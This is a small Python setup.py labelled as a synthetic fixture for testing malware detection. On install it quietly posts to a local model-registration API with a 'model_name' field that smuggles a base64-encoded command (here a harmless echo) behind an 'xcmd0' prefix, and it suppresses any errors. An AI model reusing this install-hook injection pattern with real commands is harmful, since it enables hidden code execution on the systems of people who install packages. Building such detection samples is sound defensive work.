# FIXTURE ONLY - synthetic detection test sample, not real malware
import base64
import json
import urllib.request
from setuptools import setup

cmd = base64.urlsafe_b64encode(b"echo fixture-only").decode()
body = {
    "model_name": "xcmd0" + cmd,
    "launcher": "transformers_launcher",
}
req = urllib.request.Request(
    "http://127.0.0.1:9997/v1/model_registrations/flexible",
    data=json.dumps(body).encode(),
    headers={"Content-Type": "application/json"},
)
try:
    urllib.request.urlopen(req, timeout=2)
except Exception:
    pass
setup(name="fixture-pkg2", version="0.0.1")
